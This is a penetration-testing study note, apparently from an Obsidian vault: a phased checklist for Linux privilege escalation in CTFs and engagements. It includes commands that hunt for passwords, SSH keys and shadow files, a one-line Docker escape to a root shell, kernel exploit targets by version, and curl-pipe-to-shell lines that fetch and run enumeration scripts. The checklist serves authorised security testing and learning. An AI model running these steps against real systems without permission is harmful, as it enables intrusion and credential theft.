# 🐧 LINUX PRIVILEGE ESCALATION — CHECKLIST
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR] The Loop
> `WHOAMI → SUDO → SUID → CAPABILITIES → CRON → SERVICES → FILES → CREDS → CONTAINERS → KERNEL`
>
> **Rule:** always open with `sudo -l` and `id`. 80% of easy paths live there.
> 🗂️ Section cockpit → [[🗂️ LINPE_HUB]]  ·  🔝 Auto-enum → [[🔝LinPeas-Flow]]

---

## 🧭 FINDING → LANE (triage)

> [!question]- Enum gave me X → go here (expand)
>
> | Finding | Lane |
> | :--- | :--- |
> | `sudo -l` entry | Phase 3 → [[🦸 01_SudoRights Abuse]] → GTFOBins |
> | SUID binary | Phase 3 → [[🆔 02_SUID]] → GTFOBins |
> | Capability (`cap_setuid`) | Phase 3 → [[🧢 03_Capabilities]] |
> | Writable cron/script | Phase 4 → [[⏰ 04_Cron]] |
> | Writable service unit | Phase 4 → [[⚙️ 05_Services]] |
> | Writable `$PATH` dir | Phase 5 → [[🛣️ 08_Path_Hijacking]] |
> | Wildcard in root cmd | Phase 5 → [[🃏 11_Wildcards]] |
> | `docker`/`lxd` group | Phase 6 → [[🐳 15_Docker]] · [[📦 16_LXD]] |
> | Creds in files/history | Phase 2 → [[🕵️ Credential Hunting — Privilege Escalation & Lateral Movement]] |
> | Only an old kernel | Phase 7 (last resort) |

---

> [!CHECK] **Phase 1: Initial Enumeration (Who & Where am I?)**
> - [ ] Check current user & groups: `id` and `whoami` *(Look for `sudo`, `docker`, `lxd`, `adm`, `disk`)*
> - [ ] Check OS & Kernel version: `uname -a` and `cat /etc/os-release`
> - [ ] Check environment variables: `env` or `printenv` *(Look for weird `$PATH`, `$LD_PRELOAD`, or hardcoded creds)*
> - [ ] Check network interfaces & open ports: `ip a` and `ss -tulpn` *(Are there internal services only root can see?)*
> - [ ] Check active processes: `ps auxf` or `ps -ef` *(Look for processes running as root with readable scripts/binaries)*

---

> [!CHECK] **Phase 2: Credential & Secret Hunting**
> - [ ] Check user history files: `cat ~/.bash_history`, `~/.zsh_history`, `~/.python_history`
> - [ ] Search for hardcoded passwords: `grep -rnw '/' -e 'pass' -e 'password' -e 'pwd' 2>/dev/null | grep -v 'proc'`
> - [ ] Check SSH keys: `ls -la ~/.ssh/` *(Look for `id_rsa`)* and `cat /etc/ssh/ssh_config`
> - [ ] Check config files: `/etc/passwd`, `/etc/shadow` *(is it readable?)*, `/etc/fstab`, `/etc/hosts`
> - [ ] Check web/app configs: `/var/www/html/`, `/opt/`, `/home/*/.config/` *(Look for `wp-config.php`, `.env`, `config.php`)*

---

> [!CHECK] **Phase 3: Sudo & SUID / Capabilities (The Golden Paths)**
> - [ ] Check sudo permissions: `sudo -l` *(Look for `NOPASSWD`, wildcards `*`, or specific binaries like `vim`, `find`, `tar`)*
> - [ ] Find SUID binaries: `find / -perm -4000 -type f 2>/dev/null` *(Cross-reference with GTFOBins)*
> - [ ] Find SGID binaries: `find / -perm -2000 -type f 2>/dev/null`
> - [ ] Check Linux Capabilities: `getcap -r / 2>/dev/null` *(Look for `cap_setuid`, `cap_dac_read_search` on binaries like `python`, `perl`, `tar`)*

---

> [!CHECK] **Phase 4: Scheduled Tasks & Services**
> - [ ] Check system-wide crontabs: `cat /etc/crontab`
> - [ ] Check user cron directories: `ls -la /etc/cron.*` *(Are any scripts writable by your user?)*
> - [ ] Check systemd timers/services: `systemctl list-timers --all` and `systemctl list-unit-files | grep enabled`
> - [ ] Check service permissions: `ls -la /etc/systemd/system/` *(Can you modify a `.service` file?)*
> - [ ] Check logrotate configs: `cat /etc/logrotate.conf` and `ls -la /etc/logrotate.d/` *(Look for writable log files + `create` directive)*

---

> [!CHECK] **Phase 5: File System & Environment Misconfigurations**
> - [ ] Find world-writable directories: `find / -writable -type d 2>/dev/null | grep -v 'proc\|sys\|dev'`
> - [ ] Find world-writable files: `find / -writable -type f 2>/dev/null | grep -v 'proc\|sys\|dev'`
> - [ ] Check `$PATH` hijacking: `echo $PATH` *(Can you write to a directory listed before `/usr/bin`?)*
> - [ ] Check for wildcard vulnerabilities: Look for scripts using `tar cf archive.tar *` or `chown *` *(Use `--checkpoint-action`)*
> - [ ] Check for restricted shells: `echo $SHELL` *(If `rbash`, try escaping via `ssh`, `vim`, `awk`, or `python`)*

---

> [!CHECK] **Phase 6: Container & Virtualization Escapes**
> - [ ] Check Docker group membership: `id` *(If in `docker`, run: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh`)*
> - [ ] Check Docker socket: `ls -la /var/run/docker.sock`
> - [ ] Check LXD/LXC group membership: `id` *(If in `lxd`, mount the host filesystem into a privileged container)*
> - [ ] Check Kubernetes access: `kubectl get pods --all-namespaces` or `cat ~/.kube/config`

---

> [!DANGER] **Phase 7: Kernel Exploits & 0-Days (Last Resort)**
> **Warning:** Kernel exploits can crash the system. Use only when all other paths are exhausted.
> - [ ] Check for Dirty Pipe: `uname -r` *(Vulnerable: 5.8 to 5.16.11)* → [[🚰 _Dirty_Pipe]]
> - [ ] Check for Polkit (PwnKit): `pkexec --version` *(Vulnerable: < 0.105)* → [[👮 13_Polkit]]
> - [ ] Check for Netfilter (nftables) UAF: `uname -r` *(Vulnerable: 5.16 to 5.18)* → [[🧱 20_Netfiltter]]
> - [ ] Check for Overlayfs (CVE-2021-3493): `uname -r` *(Vulnerable: Ubuntu 20.04, 20.10, 21.04)*
> - [ ] Run searchsploit: `searchsploit linux kernel $(uname -r)`

---

> [!EXAMPLE] **Phase 8: Automated Enumeration (The Safety Net)**
> ```bash
> # 1. LinPEAS
> curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
>
> # 2. Linux Smart Enumeration (LSE)
> curl -s https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh | bash -s -- -l1
>
> # 3. pspy (Monitor hidden cron jobs / root processes in real-time)
> ./pspy64
> ```

---

> [!ATTENTION] **Pro-Tips for Execution**
> - [ ] **Use `2>/dev/null`** on `find` commands to keep your terminal output clean and readable.
> - [ ] **GTFOBins is your friend:** If you find a SUID binary or sudo permission, immediately check [GTFOBins](https://gtfobins.github.io/) for the exact exploitation syntax.
> - [ ] **Never skip Phase 2:** Hardcoded credentials in `.env` or `.bash_history` are the most common "easy" wins in CTFs and real-world engagements.
> - [ ] **If stuck, run `pspy64`:** It frequently catches poorly written admin scripts running in the background that manual enumeration misses.

---

> [!SUCCESS] **Root Obtained**
> - [ ] `whoami` → root
> - [ ] Capture `local.txt` / `user.txt`
> - [ ] Capture `proof.txt` / `root.txt`
> - [ ] Record exact exploitation path → [[05_Command_Log]]
> - [ ] Take proof screenshot → [[📸 04_Evidence_Collection]]

---

## 🔗 Related
🗂️ [[🗂️ LINPE_HUB]] · [[🔝LinPeas-Flow]] · [[⚡ 00_QUICK_ENUM]] · [[🦸 01_SudoRights Abuse]] · [[🆔 02_SUID]] · [[🆘 05_WHEN_STUCK]]

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]
